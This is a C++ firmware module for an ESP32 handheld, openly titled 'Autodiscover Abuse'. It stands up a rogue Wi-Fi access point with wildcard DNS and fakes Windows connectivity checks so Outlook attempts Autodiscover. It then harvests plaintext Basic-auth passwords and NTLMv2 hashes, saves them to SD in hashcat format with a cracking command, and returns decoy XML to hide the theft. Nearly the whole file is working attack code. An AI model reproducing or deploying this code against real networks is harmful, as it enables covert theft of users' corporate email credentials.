#pragma once
// Autodiscover Abuse - faithful port of V1 autodiscoverAbuse()/adHandleClient()/
// adUpdateCaptureUI()/adUpdateWaitingUI() and the ad* helpers (ino 39185-39937).
// Raises a rogue AP + wildcard DNS + a raw HTTP server on :80 that answers the
// OS connectivity checks (so Windows shows "Connected" and Outlook starts
// Autodiscover), serves a 401 offering BOTH Basic and NTLM, and captures:
//   - Basic Auth  -> plaintext user:pass
//   - NTLM Type1  -> sends a Type2 challenge -> parses Type3 -> NTLMv2 hash
// then returns a valid Autodiscover XML as camouflage. Hashes are written in the
// hashcat -m 5600 format to /evil/NTLM/ntlm_hashes.txt (shared with Responder /
// WPAD / the NTLM Crack module) plus a readable /evil/autodiscover_creds.txt.
// Device-agnostic: Display/Nav/Storage/radio only. The NTLM Type2 blob and the
// NTLMv2 extraction are byte-for-byte ports of V1 autodiscover's
// buildType2Challenge()/adSaveNtlmHash() (ino 6052/39308).
#include <Arduino.h>
#include <WiFi.h>
#include <DNSServer.h>
#include <mbedtls/base64.h>
#include <sys/time.h>
#include <vector>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/board.h"   // boardLed/boardBeep: V1 adFlashCapture feedback
#include "../../core/theme.h"   // theme() colors for the exit summary screen
#include "../../core/layout.h"  // responsive lay:: helpers (byte-identical on the Cardputer)

namespace evil {

namespace ad_detail {
static DNSServer   g_dns;
static WiFiServer  g_http(80);   // raw TCP: NTLM needs same-connection keep-alive

inline uint64_t winTimestamp() {
  struct timeval tv; gettimeofday(&tv, NULL);
  return (uint64_t)(tv.tv_sec + 11644473600ULL) * 10000000ULL + (uint64_t)tv.tv_usec * 10ULL;
}
inline String b64(const uint8_t* d, size_t n) {
  size_t need = ((n + 2) / 3) * 4 + 4, outl = 0;
  std::vector<uint8_t> o(need);
  if (mbedtls_base64_encode(o.data(), need, &outl, d, n) != 0) return "";
  return String((char*)o.data());
}
inline bool b64dec(const String& in, std::vector<uint8_t>& out) {
  String s = in; s.trim();
  size_t need = (s.length() * 3) / 4 + 4, outl = 0;
  out.resize(need);
  if (mbedtls_base64_decode(out.data(), need, &outl,
        (const uint8_t*)s.c_str(), s.length()) != 0) { out.clear(); return false; }
  out.resize(outl); return true;
}
// 0 = not NTLM, else message type (1/2/3)
inline int ntlmType(const String& b64tok) {
  std::vector<uint8_t> r;
  if (!b64dec(b64tok, r) || r.size() < 12) return 0;
  if (memcmp(r.data(), "NTLMSSP\0", 8) != 0) return 0;
  return (int)(r[8] | (r[9] << 8));
}
}  // namespace ad_detail

class AutodiscoverModule : public Module {
 public:
  const char* name() const override { return "Autodiscover Abuse"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 20; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    basic_ = ntlm_ = 0; lastUser_ = lastEmail_ = lastDomain_ = lastClient_ = lastType_ = "";
    anim_ = 0; uiBasic_ = uiNtlm_ = -1; uiUser_ = uiType_ = ""; lastUi_ = 0;
    for (int i = 0; i < 8; ++i) challenge_[i] = (uint8_t)esp_random();

    // V1 (ino:39868): ssid = clonedSSID.isEmpty() ? "Evil-Cardputer" : clonedSSID.
    // V2 stores clonedSSID under "portal_ssid" (what Set SSID / web setup / EvilTwin write);
    // this read "clone_ssid" (a key no setter writes) so it always fell back to the default.
    ssid_ = storage().cfgStr("portal_ssid", "");
    if (ssid_.length() == 0) ssid_ = "Evil-Cardputer";
    String pass = storage().cfgStr("portal_pass", "");

    // V1 (ino:39870): keep an existing STA uplink up (WIFI_MODE_APSTA) and only
    // drop to AP-only when there is no STA connection.
    if (WiFi.localIP().toString() == "0.0.0.0") WiFi.mode(WIFI_MODE_AP);
    else                                        WiFi.mode(WIFI_MODE_APSTA);
    IPAddress apIP(192, 168, 4, 1);
    WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
    if (pass.length() >= 8) WiFi.softAP(ssid_.c_str(), pass.c_str(), 1, false, 10);
    else                    WiFi.softAP(ssid_.c_str(), nullptr, 1, false, 10);

    ad_detail::g_dns.start(53, "*", WiFi.softAPIP());
    ad_detail::g_http.begin();
    ad_detail::g_http.setNoDelay(true);
    drawWaiting(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK) { drawExitSummary(ctx); return Tick::DONE; }
    ad_detail::g_dns.processNextRequest();

    WiFiClient c = ad_detail::g_http.available();
    if (c) handleClient(c);

    uint32_t now = millis();
    if (now - lastUi_ > 500) {
      lastUi_ = now;
      if (basic_ + ntlm_ > 0) drawCapture(ctx);
      else                    drawWaiting(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    ad_detail::g_http.stop();
    ad_detail::g_dns.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    radio().release();
  }

 private:
  // ---------- raw HTTP helpers (V1 httpReadLine / httpReadHeaders) ----------
  String readLine(WiFiClient& c, uint32_t to = 3000) {
    String s; uint32_t t0 = millis();
    while (millis() - t0 < to) {
      if (!c.available()) { if (!c.connected()) break; delay(1); continue; }
      char ch = c.read();
      if (ch == '\n') break;
      if (ch != '\r') s += ch;
      else { /* swallow */ }
      if (s.length() > 1024) break;
    }
    return s;
  }
  String readHeaders(WiFiClient& c, uint32_t to = 3000) {
    String h; uint32_t t0 = millis();
    while (millis() - t0 < to) {
      String l = readLine(c, to);
      if (l.length() == 0) break;
      h += l; h += "\r\n";
      if (h.length() > 4096) break;
    }
    return h;
  }
  static String getHeader(const String& headers, const String& name) {
    String lo = headers; lo.toLowerCase();
    String nl = name; nl.toLowerCase();
    int idx = lo.indexOf(nl + ":");
    if (idx < 0) return "";
    int vs = idx + name.length() + 1;
    int le = headers.indexOf("\r\n", vs);
    if (le < 0) le = headers.length();
    String v = headers.substring(vs, le); v.trim(); return v;
  }
  static bool isAutodiscoverUri(const String& uri) {
    String lo = uri; lo.toLowerCase();
    return lo.indexOf("/autodiscover") >= 0;
  }
  // V1 adConnectivityResponse verbatim
  static String connResponse(const String& uri) {
    if (uri == "/wpad.dat") {
      const char* pac = "function FindProxyForURL(url, host) { return \"DIRECT\"; }";
      return String("HTTP/1.1 200 OK\r\nContent-Type: application/x-ns-proxy-autoconfig\r\n"
        "Content-Length: ") + String(strlen(pac)) + "\r\nConnection: close\r\n\r\n" + pac;
    }
    if (uri == "/connecttest.txt")
      return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 22\r\nConnection: close\r\n\r\nMicrosoft Connect Test";
    if (uri == "/ncsi.txt")
      return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 14\r\nConnection: close\r\n\r\nMicrosoft NCSI";
    if (uri == "/fwlink" || uri.startsWith("/fwlink/"))
      return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK";
    if (uri == "/generate_204" || uri == "/gen_204")
      return "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n";
    if (uri == "/hotspot-detect.html" || uri == "/library/test/success.html")
      return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 68\r\nConnection: close\r\n\r\n<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>";
    if (uri == "/success.txt" || uri == "/check_network_status.txt")
      return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 7\r\nConnection: close\r\n\r\nsuccess";
    return "";
  }
  static String domainFromHost(const String& host) {
    String h = host; int c = h.indexOf(':'); if (c > 0) h = h.substring(0, c); h.trim();
    if (h.startsWith("autodiscover.") || h.startsWith("Autodiscover.")) return h.substring(13);
    return h;
  }
  static String domainFromEmail(const String& e) { int a = e.indexOf('@'); return a > 0 ? e.substring(a + 1) : ""; }
  static String extractEmail(const String& body) {
    int s = body.indexOf("<EMailAddress>"); if (s < 0) return ""; s += 14;
    int e = body.indexOf("</EMailAddress>", s); if (e < 0) return "";
    return body.substring(s, e);
  }
  static String xmlResponse(const String& domain) {
    return "<?xml version=\"1.0\" encoding=\"utf-8\"?>\r\n"
      "<Autodiscover xmlns=\"http://schemas.microsoft.com/exchange/autodiscover/responseschema/2006\">\r\n"
      "  <Response xmlns=\"http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a\">\r\n"
      "    <Account>\r\n      <AccountType>email</AccountType>\r\n      <Action>settings</Action>\r\n"
      "      <Protocol>\r\n        <Type>EXCH</Type>\r\n        <Server>mail." + domain + "</Server>\r\n"
      "        <AuthPackage>Basic</AuthPackage>\r\n"
      "        <ASUrl>https://mail." + domain + "/EWS/Exchange.asmx</ASUrl>\r\n"
      "        <EwsUrl>https://mail." + domain + "/EWS/Exchange.asmx</EwsUrl>\r\n"
      "      </Protocol>\r\n    </Account>\r\n  </Response>\r\n</Autodiscover>\r\n";
  }
  static bool decodeBasic(const String& hdr, String& user, String& pass) {
    int idx = hdr.indexOf("Basic "); if (idx < 0) return false;
    std::vector<uint8_t> raw;
    if (!ad_detail::b64dec(hdr.substring(idx + 6), raw) || raw.empty()) return false;
    String cred; for (auto b : raw) cred += (char)b;
    int col = cred.indexOf(':'); if (col < 0) return false;
    user = cred.substring(0, col); pass = cred.substring(col + 1);
    return user.length() > 0 && pass.length() > 0;
  }

  // ---- NTLM Type2 challenge blob: byte-for-byte port of V1 buildType2Challenge
  // (ino 6052-6123). Same identity strings, NegotiateFlags 0x02880205, Windows
  // version block (10.0 build 18362, rev 0x0F) and AV-pair set, and the 8-byte
  // server challenge is reseeded with esp_random() on every Type1 (ino 6072). ----
  void buildType2(uint8_t* buf, uint16_t* len) {
    const char* TargetNameAscii = "EVILM5";
    const char* NbDomain        = "EVILM5";
    const char* NbComputer      = "EVILPROXY";
    const char* DnsDomain       = "lan";
    const char* DnsComputer     = "evilm5.lan";
    auto put16 = [](uint8_t* p, uint16_t v) { p[0] = v & 0xFF; p[1] = (v >> 8) & 0xFF; };
    auto put32 = [](uint8_t* p, uint32_t v) {
      p[0] = v & 0xFF; p[1] = (v >> 8) & 0xFF; p[2] = (v >> 16) & 0xFF; p[3] = (v >> 24) & 0xFF;
    };
    auto putU16 = [](uint8_t* p, const char* s) -> int {
      int n = 0; while (*s) { p[n++] = (uint8_t)*s++; p[n++] = 0x00; } return n;
    };

    int o = 0;
    memcpy(buf, "NTLMSSP\0", 8); o = 8;        // signature
    put32(buf + o, 0x00000002); o += 4;         // MessageType = 2
    int offTargetLen = o; o += 8;               // TargetName security buffer (patched below)
    put32(buf + o, 0x02880205); o += 4;         // NegotiateFlags (UNICODE|REQ_TARGET|NTLM|EXT_SESSIONSEC|TARGET_INFO|VERSION)
    for (int i = 0; i < 8; i++) { challenge_[i] = (uint8_t)(esp_random() & 0xFF); buf[o++] = challenge_[i]; }
    for (int i = 0; i < 8; i++) buf[o++] = 0x00;  // Reserved (8 bytes)
    int offTILen = o; o += 8;                   // TargetInfo security buffer (patched below)
    // Version: ProductMajor 0x0A, ProductMinor 0x00, Build 18362, reserved, NTLMRevision 0x0F
    buf[o++] = 0x0A; buf[o++] = 0x00; put16(buf + o, 18362); o += 2;
    buf[o++] = 0x00; buf[o++] = 0x00; buf[o++] = 0x00; buf[o++] = 0x0F;

    uint32_t tnOff = (uint32_t)o;               // Payload: TargetName (UTF-16LE)
    int tnLen = putU16(buf + o, TargetNameAscii); o += tnLen;
    uint32_t tiOff = tnOff + (uint32_t)tnLen;    // TargetInfo AV pairs
    int tiStart = o;
    auto addAv = [&](uint16_t type, const char* s) {
      put16(buf + o, type); o += 2;
      put16(buf + o, (uint16_t)(strlen(s) * 2)); o += 2;
      o += putU16(buf + o, s);
    };
    addAv(0x0002, NbDomain);     // MsvAvNbDomainName
    addAv(0x0001, NbComputer);   // MsvAvNbComputerName
    addAv(0x0004, DnsDomain);    // MsvAvDnsDomainName
    addAv(0x0003, DnsComputer);  // MsvAvDnsComputerName
    put16(buf + o, 0x0000); o += 2; put16(buf + o, 0x0000); o += 2;  // MsvAvEOL
    int tiLen = o - tiStart;

    put16(buf + offTargetLen + 0, (uint16_t)tnLen); put16(buf + offTargetLen + 2, (uint16_t)tnLen);
    put32(buf + offTargetLen + 4, tnOff);
    put16(buf + offTILen + 0, (uint16_t)tiLen); put16(buf + offTILen + 2, (uint16_t)tiLen);
    put32(buf + offTILen + 4, tiOff);
    *len = (uint16_t)o;
  }

  // ---- V1 adFlashCapture (ino 39337): LED blink + tone pair on every capture.
  // Basic = blue 3x + 880/1100Hz, NTLM = purple 3x + 660/880Hz. boardLed honors
  // the ledOn setting; boardBeep is gated by the speaker/soundOn init. handleClient
  // runs on the main loop, so the same blocking delays as V1 are fine. ----
  void flashCapture(bool isBasic) {
    for (int i = 0; i < 3; i++) {
      if (isBasic) boardLed(0, 0, 255); else boardLed(128, 0, 255);
      delay(100); boardLedOff(); delay(100);
    }
    if (isBasic) { boardBeep(880, 150); delay(200); boardBeep(1100, 150); }
    else         { boardBeep(660, 150); delay(200); boardBeep(880, 150); }
  }

  // ---- V1 waitAndReturnToMenu (ino 7988): centered, word-wrapped, size 1.5,
  // menuTextUnfoc, held ~1500ms. Honors embedded '\n' as hard line breaks. ----
  void drawExitSummary(Context& ctx) {
    Display& d = ctx.display;
    String msg = String("Autodiscover stopped\nBasic: ") + basic_ + " (plaintext)\nNTLMv2: " +
                 ntlm_ + " (hash)\n";
    if (basic_ + ntlm_ > 0) msg += "Saved to SD:/evil/";
    const int screenW = d.width(), charWidth = lay::px(d, 10), maxCols = screenW / charWidth;
    d.clear(color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    std::vector<String> lines; String cur = "";
    for (int i = 0; i < (int)msg.length(); i++) {
      char ch = msg.charAt(i);
      if (ch == '\n') { lines.push_back(cur); cur = ""; continue; }
      if (ch == ' ' && (int)cur.length() >= maxCols) { lines.push_back(cur); cur = ""; }
      cur += ch;
      if ((int)cur.length() >= maxCols) {
        int ls = cur.lastIndexOf(' ');
        if (ls != -1) { lines.push_back(cur.substring(0, ls)); cur = cur.substring(ls + 1); }
        else { lines.push_back(cur); cur = ""; }
      }
    }
    if (cur.length() > 0) lines.push_back(cur);
    int totalH = (int)lines.size() * lay::px(d, 12);
    int startY = (d.height() - totalH) / 2;
    for (int i = 0; i < (int)lines.size(); i++) {
      int lw = (int)lines[i].length() * charWidth;
      int sx = (screenW - lw) / 2;
      d.text(sx, startY + i * lay::px(d, 12), lines[i].c_str());
    }
    d.flush();
    delay(1500);
  }

  // ---- NTLMv2 Type3 -> hashcat -m 5600 (byte-identical to Responder / V1) ----
  void extractHash(uint8_t* ntlm, uint32_t total, const String& clientIp) {
    auto le16 = [](uint8_t* p) -> uint16_t { return p[0] | (p[1] << 8); };
    auto le32 = [](uint8_t* p) -> uint32_t { return p[0] | (p[1] << 8) | (p[2] << 16) | (p[3] << 24); };
    uint16_t ntLen = le16(ntlm + 20); uint32_t ntOff = le32(ntlm + 24);
    uint16_t domLen = le16(ntlm + 28); uint32_t domOff = le32(ntlm + 32);
    uint16_t usrLen = le16(ntlm + 36); uint32_t usrOff = le32(ntlm + 40);
    auto u16 = [&](uint32_t o, uint16_t l) -> String {
      String s; if ((uint64_t)o + l > total) return s;   // uint64: attacker 32-bit o must not wrap
      for (uint16_t i = 0; i < l; i += 2) s += (char)ntlm[o + i]; return s;
    };
    String domain = u16(domOff, domLen), username = u16(usrOff, usrLen);
    if (username.length() == 0 || ntLen < 16 || (uint64_t)ntOff + ntLen > total) return;   // uint64: attacker 32-bit ntOff must not wrap
    // V1 saveHashcatFormat (ino:5974/6002) / toHex: LOWERCASE hex, and each line is
    // prefixed with a "----" separator line.
    char ch[17]; for (int i = 0; i < 8; ++i) sprintf(ch + 2 * i, "%02x", challenge_[i]); ch[16] = '\0';
    String rh; for (uint16_t i = 0; i < ntLen; ++i) { char h[3]; sprintf(h, "%02x", ntlm[ntOff + i]); rh += h; }
    String proof = rh.substring(0, 32), blob = rh.substring(32);
    String fh = String("------------------------------------\n") + username + "::" + domain + ":" + String(ch) + ":" + proof + ":" + blob;
    storage().appendLine("/evil/NTLM/ntlm_hashes.txt", fh);
    // V1 adSaveNtlmHash (ino:39313-39323): multi-line human-readable block.
    storage().appendLine("/evil/autodiscover_creds.txt",
      "========== AUTODISCOVER — NTLMv2 HASH ==========\nTimestamp: " + String(millis() / 1000) +
      "\nClient IP: " + clientIp + "\nUser: " + username + "\nDomain: " + domain +
      "\nHash saved to /evil/NTLM/ntlm_hashes.txt"
      "\nCrack with: hashcat -m 5600 ntlm_hashes.txt wordlist.txt"
      "\n=================================================");
    lastUser_ = username; lastDomain_ = domain; lastClient_ = clientIp;
    lastEmail_ = username + "@" + domain; lastType_ = "NTLMv2";
    ntlm_++;
  }

  void saveBasic(const String& email, const String& user, const String& pass,
                 const String& domain, const String& ip) {
    // V1 adSaveBasicCreds (ino:39280-39291): multi-line human-readable block.
    storage().appendLine("/evil/autodiscover_creds.txt",
      "========== AUTODISCOVER — BASIC AUTH ==========\nTimestamp: " + String(millis() / 1000) +
      "\nEmail: " + email + "\nUser: " + user + "\nPassword: " + pass +
      "\nDomain: " + domain + "\nClient IP: " + ip +
      "\n================================================");
    // V1 saveCredentials (ino:7023-7027): labels carry a trailing space before '\n'.
    storage().appendLine("/evil/credentials.txt",
      "-- Email -- \n" + email + "\n-- Password -- \n" + pass + "\n-- Portal -- \nAutodiscover-Basic\n-- SSID -- \n" + ssid_ + "\n------------------");
    // V1 saveCredentials (ino:7029-7038): blue NeoPixel double-flash on save,
    // gated by ledOn (boardLed honors it).
    for (int i = 0; i < 2; i++) { boardLed(0, 0, 255); delay(150); boardLedOff(); delay(150); }
  }

  // ---- the V1 adHandleClient state machine ----
  void handleClient(WiFiClient& c) {
    String reqLine = readLine(c); reqLine.trim();
    if (reqLine.length() == 0) { c.stop(); return; }
    int sp1 = reqLine.indexOf(' '), sp2 = reqLine.indexOf(' ', sp1 + 1);
    String method = sp1 > 0 ? reqLine.substring(0, sp1) : "";
    String uri    = (sp1 > 0 && sp2 > sp1) ? reqLine.substring(sp1 + 1, sp2) : "";

    if (method == "CONNECT") {
      c.print("HTTP/1.1 400 Bad Request\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
      c.flush(); c.stop(); return;
    }
    String headers = readHeaders(c);
    String body;
    if (method == "POST") {
      int cl = getHeader(headers, "Content-Length").toInt();
      if (cl > 0 && cl < 2048) {
        uint32_t t0 = millis();
        while ((int)c.available() < cl && millis() - t0 < 3000) delay(1);
        while (c.available() && (int)body.length() < cl) body += (char)c.read();
      }
    }

    String cr = connResponse(uri);
    if (cr.length() > 0) { c.print(cr); c.flush(); c.stop(); return; }
    if (!isAutodiscoverUri(uri)) {
      c.print("HTTP/1.1 404 Not Found\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
      c.flush(); c.stop(); return;
    }

    String authHeader = getHeader(headers, "Authorization");
    String host = getHeader(headers, "Host");
    String clientIp = c.remoteIP().toString();
    String emailBody = extractEmail(body);

    // CASE A: Basic -> plaintext
    if (authHeader.indexOf("Basic ") >= 0) {
      String user, pass;
      if (decodeBasic(authHeader, user, pass)) {
        String domain, email = emailBody;
        if (email.length() > 0) domain = domainFromEmail(email);
        else { domain = domainFromHost(host); email = user + "@" + domain; }
        lastUser_ = user; lastEmail_ = email; lastDomain_ = domain;
        lastClient_ = clientIp; lastType_ = "BASIC"; basic_++;
        saveBasic(email, user, pass, domain, clientIp);
        flashCapture(true);                       // V1 adFlashCapture(true) (ino:39546)
        String xml = xmlResponse(domain);
        c.print("HTTP/1.1 200 OK\r\nContent-Type: text/xml\r\nContent-Length: " +
                String(xml.length()) + "\r\nConnection: close\r\n\r\n" + xml);
        c.flush(); c.stop(); return;
      }
    }

    // CASE B: NTLM
    if (authHeader.indexOf("NTLM ") >= 0) {
      String tok = authHeader.substring(authHeader.indexOf("NTLM ") + 5); tok.trim();
      int mt = ad_detail::ntlmType(tok);
      if (mt == 1) {
        uint8_t t2[700]; uint16_t t2l = 0; buildType2(t2, &t2l);
        c.print("HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM " +
                ad_detail::b64(t2, t2l) + "\r\nContent-Length: 0\r\nConnection: Keep-Alive\r\n\r\n");
        c.flush();
        String rl2 = readLine(c, 5000); rl2.trim();
        if (rl2.length() == 0) { c.stop(); return; }
        String h2 = readHeaders(c, 4000);
        String auth2 = getHeader(h2, "Authorization");
        bool gotType3 = false;
        if (auth2.indexOf("NTLM ") >= 0) {
          String b3 = auth2.substring(auth2.indexOf("NTLM ") + 5); b3.trim();
          std::vector<uint8_t> raw;
          if (ad_detail::ntlmType(b3) == 3 && ad_detail::b64dec(b3, raw) && raw.size() > 52) {
            gotType3 = true;
            int before = ntlm_;
            extractHash(raw.data(), raw.size(), clientIp);
            if (emailBody.length() > 0) lastEmail_ = emailBody;   // V1: prefer client <EMailAddress> over user@domain
            if (ntlm_ > before) flashCapture(false);  // V1 adFlashCapture(false) (ino:39639)
          }
        }
        if (!gotType3) {   // V1 ino:39666: no valid Type3 -> 401 + close (don't fake success, so the client retries)
          c.print("HTTP/1.1 401 Unauthorized\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");   // V1 header order (ino:39666)
          c.flush(); c.stop(); return;
        }
        String domain = domainFromHost(host); if (domain.length() == 0) domain = lastDomain_;
        if (domain.length() == 0) domain = "company.local";
        String xml = xmlResponse(domain);
        c.print("HTTP/1.1 200 OK\r\nContent-Type: text/xml\r\nContent-Length: " +
                String(xml.length()) + "\r\nConnection: close\r\n\r\n" + xml);
        c.flush(); c.stop(); return;
      } else if (mt == 3) {
        std::vector<uint8_t> raw;
        if (ad_detail::b64dec(tok, raw) && raw.size() > 52) {
          int before = ntlm_;
          extractHash(raw.data(), raw.size(), clientIp);
          if (emailBody.length() > 0) lastEmail_ = emailBody;   // V1: prefer client <EMailAddress> over user@domain
          if (ntlm_ > before) flashCapture(false);   // V1 adFlashCapture(false) (ino:39682)
        }
        String domain = domainFromHost(host); if (domain.length() == 0) domain = "company.local";
        String xml = xmlResponse(domain);
        c.print("HTTP/1.1 200 OK\r\nContent-Type: text/xml\r\nContent-Length: " +
                String(xml.length()) + "\r\nConnection: close\r\n\r\n" + xml);
        c.flush(); c.stop(); return;
      }
    }

    // CASE C: no creds -> 401 offering Basic + NTLM (Basic first)
    c.print("HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Basic realm=\"Exchange Server\"\r\n"
            "WWW-Authenticate: NTLM\r\nContent-Type: text/plain\r\nContent-Length: 12\r\n"
            "Connection: close\r\n\r\nUnauthorized");
    c.flush(); c.stop();
  }

  // ---------- UI (pixel-exact V1) ----------
  static constexpr Color C_DARK = 0x7BEF;   // TFT_DARKGREY

  void drawWaiting(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    // 128px fit: V1's 1.3x status text only fits ~16 chars on the AWOK Mini; drop it
    // to 1.0 (body) there so the AP/mode/counter lines fit. >=240px keeps the 1.3x look.
    const float sz = (d.width() < 240) ? lay::body(d) : 1.3f * lay::scale(d);   // was `: sz` (self-init UB: garbage scale on wide panels like Tab5)
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 5), "AUTODISCOVER");
    String ap = String("AP: ") + ssid_; { int m = d.width() / 6; if ((int)ap.length() > m) ap = ap.substring(0, m); }
    d.setText(color::White, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 25), ap.c_str());
    d.setText(color::Cyan, color::Black, sz);  d.text(lay::px(d, 5), lay::px(d, 42), d.width() < 240 ? "Mode: Basic+NTLM" : "Mode: Basic + NTLM");   // narrow: drop spaces so it fits 128px
    String w = "Waiting Outlook";
    for (int i = 0; i < (int)(anim_ % 4); i++) w += ".";
    w += "   ";
    d.setText(color::Yellow, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 60), w.c_str());
    char l[32];
    d.setText(C_DARK, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 80), "Clients: ");
    snprintf(l, sizeof(l), "%d", WiFi.softAPgetStationNum());
    d.setText(color::White, color::Black, sz); d.text(lay::px(d, 5) + d.textWidth("Clients: "), lay::px(d, 80), l);
    d.setText(C_DARK, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 95), "Captures: ");
    snprintf(l, sizeof(l), "%d", basic_ + ntlm_);
    d.setText(color::White, color::Black, sz); d.text(lay::px(d, 5) + d.textWidth("Captures: "), lay::px(d, 95), l);
    d.setText(C_DARK, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "BACKSPACE = exit");
    d.flush();
    anim_++;
  }

  void drawCapture(Context& ctx) {
    Display& d = ctx.display;
    // V1 adUpdateCaptureUI (ino:39726-39732): repaint only on a real change.
    if (lastUser_ == uiUser_ && lastType_ == uiType_ && basic_ == uiBasic_ && ntlm_ == uiNtlm_) return;
    uiUser_ = lastUser_; uiType_ = lastType_; uiBasic_ = basic_; uiNtlm_ = ntlm_;
    d.clear(color::Black);
    // 128px fit: 1.3x status text -> body on the AWOK Mini; unchanged on >=240px.
    const float sz = (d.width() < 240) ? lay::body(d) : 1.3f * lay::scale(d);   // was `: sz` (self-init UB: garbage scale on wide panels like Tab5)
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 3), "AUTODISCOVER");
    // counters
    char n[16];
    d.setText(color::Cyan, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 20), "Basic: ");
    int x = lay::px(d, 5) + d.textWidth("Basic: "); snprintf(n, sizeof(n), "%d", basic_);
    d.setText(color::White, color::Black, sz); d.text(x, lay::px(d, 20), n); x += d.textWidth(n);
    d.setText(color::Cyan, color::Black, sz); d.text(x, lay::px(d, 20), "  NTLMv2: "); x += d.textWidth("  NTLMv2: ");
    snprintf(n, sizeof(n), "%d", ntlm_);
    d.setText(color::White, color::Black, sz); d.text(x, lay::px(d, 20), n);
    // type
    if (lastType_ == "BASIC") { d.setText(color::Green, color::Black, sz);  d.text(lay::px(d, 5), lay::px(d, 37), "[PLAINTEXT]"); }
    else                      { d.setText(color::Yellow, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 37), "[NTLMv2 HASH]"); }
    d.setText(color::White, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 54), "Email: ");
    String em = lastEmail_; { int m = lay::fit(28, d.width() / 6); if ((int)em.length() > m) em = em.substring(0, m > 3 ? m - 3 : m) + "..."; }
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 67), em.c_str());
    String ud = lastUser_ + " @ " + lastDomain_; { int m = d.width() / 6; if ((int)ud.length() > m) ud = ud.substring(0, m); }
    d.setText(C_DARK, color::Black, sz); d.text(lay::px(d, 5), lay::px(d, 85), ud.c_str());
    d.text(lay::px(d, 5), lay::px(d, 100), (String("from ") + lastClient_).c_str());
    d.setText(C_DARK, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "BACKSPACE = exit");
    d.flush();
  }

  uint8_t  challenge_[8];
  String   ssid_, lastUser_, lastEmail_, lastDomain_, lastClient_, lastType_;
  String   uiUser_, uiType_;   // V1 adUiUser/adUiType: capture-UI dedup keys
  int      basic_ = 0, ntlm_ = 0, uiBasic_ = -1, uiNtlm_ = -1;
  uint32_t anim_ = 0, lastUi_ = 0;
};

}  // namespace evil
